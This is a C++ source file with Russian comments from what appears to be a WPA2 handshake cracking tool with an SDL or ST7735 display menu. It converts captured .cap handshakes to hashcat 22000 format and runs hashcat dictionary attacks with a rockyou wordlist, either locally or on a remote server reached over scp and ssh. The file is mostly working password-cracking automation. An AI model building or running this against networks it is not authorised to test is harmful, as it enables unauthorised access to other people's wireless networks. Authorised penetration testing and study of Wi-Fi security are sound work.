#include "crypto.h"
#include "utils.h"
#include "input.h"      // ← для get_keypress, disable_raw_mode
#include <iostream>
#include <cstdlib>
#include <fstream>
#include <string>
#include <filesystem>

#ifdef USE_DEVICE_DISPLAY
#include "ui/st7735_display.h"
#include "ui/st7735_render.h"
#else
#include "ui/sdl_display.h"    // ← для draw_decrypt_menu, draw_networks_menu
#endif

//-----------------------------------------------------
//              Конвертация .cap → .22000
//-----------------------------------------------------

void convert_to_22000() {
    // Останавливаем monitor режим, если был активен
    std::system("sudo airmon-ng stop wlp0s20f3mon 2>/dev/null");
    std::system("sudo systemctl restart NetworkManager");
    
    // Путь к папке с хэшами
    const char* home = std::getenv("HOME");
    std::string handshake_dir = std::string(home) + "/Automated-WPA2-Handshake-Cracking-Script/handshake";
    
    std::cout << "\n=============================================" << std::endl;
    std::cout << "\033[0;32mКонвертация .cap файла в формат 22000\033[0m" << std::endl;
    std::cout << "=============================================" << std::endl;
    std::cout << "Файлы для конвертации находятся в: " << handshake_dir << std::endl;
    
    std::cout << "Пожалуйста введите название файла (без расширения): ";
    std::string name_for_file_cap;
    std::cin >> name_for_file_cap;
    std::cout << std::endl;
    
    // Полный путь к .cap файлу
    std::string cap_path = handshake_dir + "/" + name_for_file_cap + ".cap";
    std::string output_path = handshake_dir + "/" + name_for_file_cap + ".22000";
    
    std::string command = "hcxpcapngtool -o " + shellEscape(output_path) + " " + shellEscape(cap_path);
    
    std::cout << "\033[0;36mКонвертируем файл: " << cap_path << "\033[0m" << std::endl;
    int hash = std::system(command.c_str());
    
    if (hash == 0) {
        std::cout << "\033[0;32mПобеда! Файл преобразован и сохранён в: " << output_path << "\033[0m" << std::endl;
        std::cout << "Файл готов к отправке на сервер или локальному взлому" << std::endl;
    } else {
        std::cout << "\033[0;31mОшибка при конвертации. Проверьте путь к файлу.\033[0m" << std::endl;
    }
}

//-----------------------------------------------------
//              Проверка имени файла (безопасность)
//-----------------------------------------------------

bool isSafeFilename(const std::string& filename) {
    if (filename.empty()) return false;
    for (char c : filename) {
        if (!isalnum(c) && c != '.' && c != '-' && c != '_') {
            return false;
        }
    }
    return true;
}

//-----------------------------------------------------
//              Расшифровка (локально или по SSH)
//-----------------------------------------------------

void decrypt_wpa() {
    // Путь к папке с хэшами
    const char* home = std::getenv("HOME");
    std::string handshake_dir = std::string(home) + "/Automated-WPA2-Handshake-Cracking-Script/handshake";

    int local_or_server = 0;  // 0 = локально, 1 = сервер
    int running = 1;

#ifdef USE_DEVICE_DISPLAY
    draw_decrypt_menu_st7735(local_or_server);
#else
    draw_decrypt_menu(local_or_server);  // эту функцию лучше вынести в display.cpp
#endif

    while (running) {
        int key = get_keypress();  // из input.h

        switch (key) {
            case 1000:
                if (local_or_server > 0) { 
                    local_or_server--; 
#ifdef USE_DEVICE_DISPLAY
                    draw_decrypt_menu_st7735(local_or_server);
#else
                    draw_decrypt_menu(local_or_server);
#endif
                }
                break;
            case 1001:
                if (local_or_server < 1) { 
                    local_or_server++; 
#ifdef USE_DEVICE_DISPLAY
                    draw_decrypt_menu_st7735(local_or_server);
#else
                    draw_decrypt_menu(local_or_server);
#endif
                }
                break;
            case 2000:
                running = 0;
                break;
        }
    }
    disable_raw_mode();  // из input.h
    std::cout << "Пожалуйста введите имя файла (без расширения): ";
    std::string file_name;
    std::cin >> file_name;
    
    // Проверка безопасности
    if (!isSafeFilename(file_name)) {
        std::cerr << "\033[0;31mОшибка: имя файла содержит недопустимые символы\033[0m" << std::endl;
        return;
    }
    
    // Полный путь к .22000 файлу
    std::string full_filename = handshake_dir + "/" + file_name + ".22000";
    
    // ==================== ЛОКАЛЬНАЯ РАСШИФРОВКА ====================
    if (local_or_server == 0) {
        std::cout << "\033[0;32mЛокальная расшифровка\033[0m" << std::endl;
        
        // Проверяем существование файла
        std::ifstream hash_file(full_filename);
        if (!hash_file.good()) {
            std::cerr << "\033[0;31mОшибка: файл " << full_filename << " не найден!\033[0m" << std::endl;
            return;
        }
        hash_file.close();
        
        std::string dict_path_raw;
        std::cout << "Путь к словарю rockyou2024.zip: ";
        std::cin >> dict_path_raw;
        
        std::string dict_path = resolvePathStrict(dict_path_raw);  // из utils.h
        
        std::ifstream file_check(dict_path);
        if (!file_check.good()) {
            std::cerr << "\033[0;31mОшибка: словарь не найден\033[0m" << std::endl;
            return;
        }
        file_check.close();
        
        std::string local_cmd = "unzip -p " + shellEscape(dict_path) + 
                               " | hashcat -m 22000 -a 0 " + shellEscape(full_filename) + 
                               " -O -w 3";
        std::cout << "\033[0;36mВыполняется команда...\033[0m" << std::endl;
        
        int result = std::system(local_cmd.c_str());
        if (result != 0) {
            std::cerr << "\033[0;31mОшибка при выполнении hashcat\033[0m" << std::endl;
        }
    }
    
    // ==================== РАСШИФРОВКА ЧЕРЕЗ SSH ====================
    else if (local_or_server == 1) {
        std::cout << "\033[0;32mОтправка на сервер и расшифровка\033[0m" << std::endl;
        
        // Проверяем существование файла
        std::ifstream hash_file(full_filename);
        if (!hash_file.good()) {
            std::cerr << "\033[0;31mОшибка: файл " << full_filename << " не найден!\033[0m" << std::endl;
            return;
        }
        hash_file.close();
        
        std::string name_plus_ip_ssh, port, put_na_servac, server_dict_path;
        
        std::cout << "Имя и IP от SSH (имя@айпи): ";
        std::cin >> name_plus_ip_ssh;
        
        if (name_plus_ip_ssh.find('@') == std::string::npos) {
            std::cerr << "\033[0;31mОшибка: неверный формат\033[0m" << std::endl;
            return;
        }
        
        std::cout << "Порт (обычно 22): ";
        std::cin >> port;
        
        for (char c : port) {
            if (!isdigit(c)) {
                std::cerr << "\033[0;31mОшибка: порт должен быть числом\033[0m" << std::endl;
                return;
            }
        }
        
        std::cout << "Путь на сервере для сохранения: ";
        std::cin >> put_na_servac;
        
        std::cout << "Путь к словарю на сервере: ";
        std::cin >> server_dict_path;
        
        // Копируем файл на сервер через scp
        std::string scp_cmd = "scp -P " + port + " " + shellEscape(full_filename) + 
                             " " + shellEscape(name_plus_ip_ssh + ":" + put_na_servac + "/" + file_name + ".22000");
        std::cout << "\033[0;36mКопируем файл на сервер...\033[0m" << std::endl;
        
        if (std::system(scp_cmd.c_str()) != 0) {
            std::cerr << "\033[0;31mОшибка при копировании\033[0m" << std::endl;
            return;
        }
        
        // Формируем команду для выполнения на сервере
        std::string remote_cmd = "cd " + shellEscape(put_na_servac) + 
                                " && unzip -p " + shellEscape(server_dict_path) + 
                                " | hashcat -m 22000 -a 0 " + shellEscape(file_name + ".22000") + 
                                        " -O -w 3 -d 1";
        
        std::string ssh_cmd = "ssh -p " + port + " " + shellEscape(name_plus_ip_ssh) + 
                             " " + shellEscape(remote_cmd);
        std::cout << "\033[0;36mЗапускаем расшифровку на сервере...\033[0m" << std::endl;
        
        if (std::system(ssh_cmd.c_str()) != 0) {
            std::cerr << "\033[0;31mОшибка при выполнении\033[0m" << std::endl;
        }
    } else {
        std::cout << "\033[0;31mНеверный выбор\033[0m" << std::endl;
    }
}